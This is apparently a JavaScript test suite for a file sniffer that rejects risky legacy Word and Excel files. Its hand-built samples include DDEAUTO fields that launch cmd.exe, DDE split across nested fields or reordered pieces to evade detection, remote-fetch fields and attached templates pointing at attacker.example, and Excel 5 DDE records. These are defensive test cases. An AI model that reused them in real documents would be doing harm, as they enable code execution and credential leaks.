// Old Word and Excel files read as Word and Excel read them (src/forms/ole.mjs): a Word document's text through its piece
// table and its fields one by one (a DDE split across a nested field, text stored out of order, fields that fetch from
// another address, an attached template somewhere else), Word 6/95 and Excel 5/95 files, and two streams of one name.
// Every sample is made here, by hand.
import assert from 'node:assert/strict';
import { describe, test } from 'node:test';
import { FILE_TYPES, sniffFile as sniffAny } from '../src/forms/files.mjs';
import { makeCompound, makeDoc, record, wordParts } from './forms-files-support.mjs';

// (the readers are not reachable from a form yet, forms/files.mjs PLANNED_KINDS: these tests open them directly, by
// naming every kind, the archive and old Office kinds too)
const sniffFile = (b, o = {}) => sniffAny(b, { accept: Object.keys(FILE_TYPES), ...o });

const F = { begin: '\u0013', sep: '\u0014', end: '\u0015' };
const field = (instr, result = '') => `${F.begin}${instr}${F.sep}${result}${F.end}`;
const refused = (bytes, pattern) => {
  const r = sniffFile(bytes);
  assert.equal(r.type, null, `taken: ${JSON.stringify(r)}`);
  assert.match(r.why, pattern);
};
const taken = (bytes) => assert.deepEqual(sniffFile(bytes), { type: 'doc' });

describe('Word fields, read as Word reads them', () => {
  test('a DDE split across a nested field, in one-byte and two-byte text: refused', () => {
    const split = `Hello ${F.begin} DD${F.begin} ${F.sep}${F.end}EAUTO c:\\windows\\system32\\cmd.exe "/k calc"${F.sep}${F.end}`;
    for (const utf16 of [false, true]) refused(makeDoc(split, { utf16 }), /field inside another field|DDE field/);
    // a nested field whose result would make the word: refused too
    refused(makeDoc(`${F.begin} DD${field(' QUOTE "EAUTO" ', 'EAUTO')} c:\\x.exe${F.sep}${F.end}`), /field inside another field/);
  });

  test('text stored out of order (the piece table puts it back): a DDEAUTO across two pieces is refused', () => {
    const pieces = [`Intro ${F.begin} DD`, `EAUTO c:\\windows\\system32\\cmd.exe "/k calc" ${F.sep}${F.end} end`];
    for (const utf16 of [false, true]) refused(makeDoc(pieces.join(''), { pieces, reversed: true, utf16 }), /DDE field/);
    // the same pieces in order with plain words: taken
    const plain = ['Our brief, part one. ', 'And part two.'];
    taken(makeDoc(plain.join(''), { pieces: plain, reversed: true }));
  });

  test('fields that fetch from another address when opened: INCLUDEPICTURE, INCLUDETEXT, LINK, IMPORT (any case)', () => {
    for (const instr of [' INCLUDEPICTURE "\\\\\\\\attacker.example\\\\s\\\\a.png" \\d ', ' INCLUDETEXT "http://attacker.example/x.docx" ', ' LINK Excel.Sheet.8 "\\\\\\\\attacker.example\\\\s\\\\b.xls" "" \\a ', ' IMPORT "http://attacker.example/c.png" ', ' includepicture "http://attacker.example/d.png" ']) {
      for (const utf16 of [false, true]) refused(makeDoc(`Hi ${field(instr)} there`, { utf16 }), /field \(it fetches from another address/);
    }
    // the name is the first run of letters: no space before the address, a switch right after it, Word's older INCLUDE
    for (const instr of ['INCLUDEPICTURE"http://attacker.example/p.png"', 'includepicture\\d "http://attacker.example/q.png"', ' INCLUDE "\\\\attacker.example\\s\\x.doc" ']) {
      refused(makeDoc(`Hi ${field(instr)} there`), /field \(it fetches from another address/);
    }
    // a field that never ends is read too
    refused(makeDoc(`Hi ${F.begin} INCLUDETEXT "http://attacker.example/x"`), /INCLUDETEXT field/);
  });

  test('plain fields are taken: a page number, a date, a hyperlink (even one whose tip says "link"), a table of contents with fields in its result', () => {
    const toc = field(' TOC \\o "1-3" \\h ', `Intro ${field(' PAGEREF _Toc1 \\h ', '2')}`);
    taken(makeDoc(`Page ${field(' PAGE ', '1')} of ${field(' NUMPAGES ', '3')}. ${field(' DATE \\@ "d MMMM yyyy" ', '8 December')} ${field(' HYPERLINK "https://www.example.com/" \\o "Open this link" ', 'site')} ${toc}`));
  });

  test('an attached template from another address is refused; one on the computer is taken', () => {
    refused(makeDoc('x', { template: '\\\\attacker.example\\t\\Letter.dotm' }), /template from another address/);
    refused(makeDoc('x', { template: 'https://attacker.example/Letter.dotm' }), /template from another address/);
    refused(makeDoc('x', { template: '//attacker.example/t/Letter.dotm' }), /template from another address/);
    taken(makeDoc('x', { template: 'C:\\Users\\Jane\\AppData\\Roaming\\Microsoft\\Templates\\Normal.dotm' }));
  });

  test('the template check is linear: over a megabyte of letters in the template list takes milliseconds', () => {
    // each string is 65,535 of "慡" (bytes 61 61): read as UTF-16 they are one long word, read byte by byte "aaaa…"
    const long = '\u6161'.repeat(65535);
    const bytes = makeDoc('x', { assoc: Array.from({ length: 18 }, () => long) });
    const t = performance.now();
    assert.deepEqual(sniffFile(bytes), { type: 'doc' });
    const ms = performance.now() - t;
    assert.ok(ms < 1500, `${ms.toFixed(0)} ms for ${(18 * 65535 * 2 / 1e6).toFixed(1)} MB of letters`);
    // and a scheme still counts where a word starts
    refused(makeDoc('x', { assoc: Array.from({ length: 18 }, (_, i) => (i === 1 ? `${long.slice(0, 60000)} http://attacker.example/t.dotm` : '')) }), /template from another address/);
  });

  test('a Word 6 or 95 file is refused, in words', () => {
    for (const nFib of [0x65, 0x68]) refused(makeDoc('x', { nFib }), /Word 6 or 95/);
  });

  test('a piece table that is missing, cut off or points past the text: refused as damaged, never a hang', () => {
    const { word, table } = wordParts('Hello there');
    refused(makeCompound([{ name: 'WordDocument', data: word }]), /damaged/);
    refused(makeCompound([{ name: 'WordDocument', data: word }, { name: '1Table', data: table.subarray(0, table.length - 6) }]), /damaged/);
    const far = Buffer.from(table);
    far.writeUInt32LE(0x7fffff00, far.length - 6); // the piece's place in the stream
    refused(makeCompound([{ name: 'WordDocument', data: word }, { name: '1Table', data: far }]), /damaged/);
    const many = Buffer.from(table);
    many.writeUInt32LE(0xffffff0, many.length - 12 - 4 - 4); // the text's length, far past the stream
    refused(makeCompound([{ name: 'WordDocument', data: word }, { name: '1Table', data: many }]), /damaged/);
  });

  test('time grows in step with the fields (a thousand nested openings, many fields)', () => {
    const best = (f) => {
      let t = Infinity;
      for (let i = 0; i < 3; i++) {
        const s = performance.now();
        f();
        t = Math.min(t, performance.now() - s);
      }
      return t;
    };
    const small = makeDoc(field(' PAGE ', '1').repeat(2000), { pad: 0 });
    const big = makeDoc(field(' PAGE ', '1').repeat(8000), { pad: 0 });
    const deep = makeDoc(F.begin.repeat(40000), { pad: 0 });
    const a = best(() => sniffFile(small));
    const b = best(() => sniffFile(big));
    assert.ok(b < a * 10 + 50, `4x the fields: ${b.toFixed(1)} ms against ${a.toFixed(1)} ms`);
    assert.ok(best(() => sniffFile(deep)) < a * 40 + 200);
  });
});

describe('Excel: one workbook stream, Excel 97 and later', () => {
  const sheet = (kind) => {
    const d = Buffer.alloc(8);
    d[5] = kind;
    return record(0x0085, d);
  };
  const book = (...records) => Buffer.concat([record(0x0809, Buffer.alloc(16)), ...records, record(0x000a)]);
  test('two streams of one name, in any case: refused', () => {
    refused(makeCompound([{ name: 'Workbook', data: book(sheet(0)) }, { name: 'WORKBOOK', data: book(sheet(1)) }]), /two parts of one name/);
    refused(makeCompound([{ name: 'Workbook', data: book(sheet(0)) }, { name: 'Workbook', data: book(sheet(1)) }]), /two parts of one name/);
  });
  test('the workbook is found in any case, so a macro sheet in "WORKBOOK" is seen', () => {
    refused(makeCompound([{ name: 'WORKBOOK', data: book(sheet(1)) }]), /macros/);
    assert.deepEqual(sniffFile(makeCompound([{ name: 'workbook', data: book(sheet(0)) }])), { type: 'xls' });
  });
  test('an Excel 5 or 95 workbook ("Book") is refused, in words', () => {
    refused(makeCompound([{ name: 'Book', data: book(record(0x0023, Buffer.from('\0\0\0\0\x05\0cmd|x'))) }]), /Excel 5 or 95/);
    refused(makeCompound([{ name: 'Book', data: book(sheet(0)) }]), /Excel 5 or 95/);
  });
});
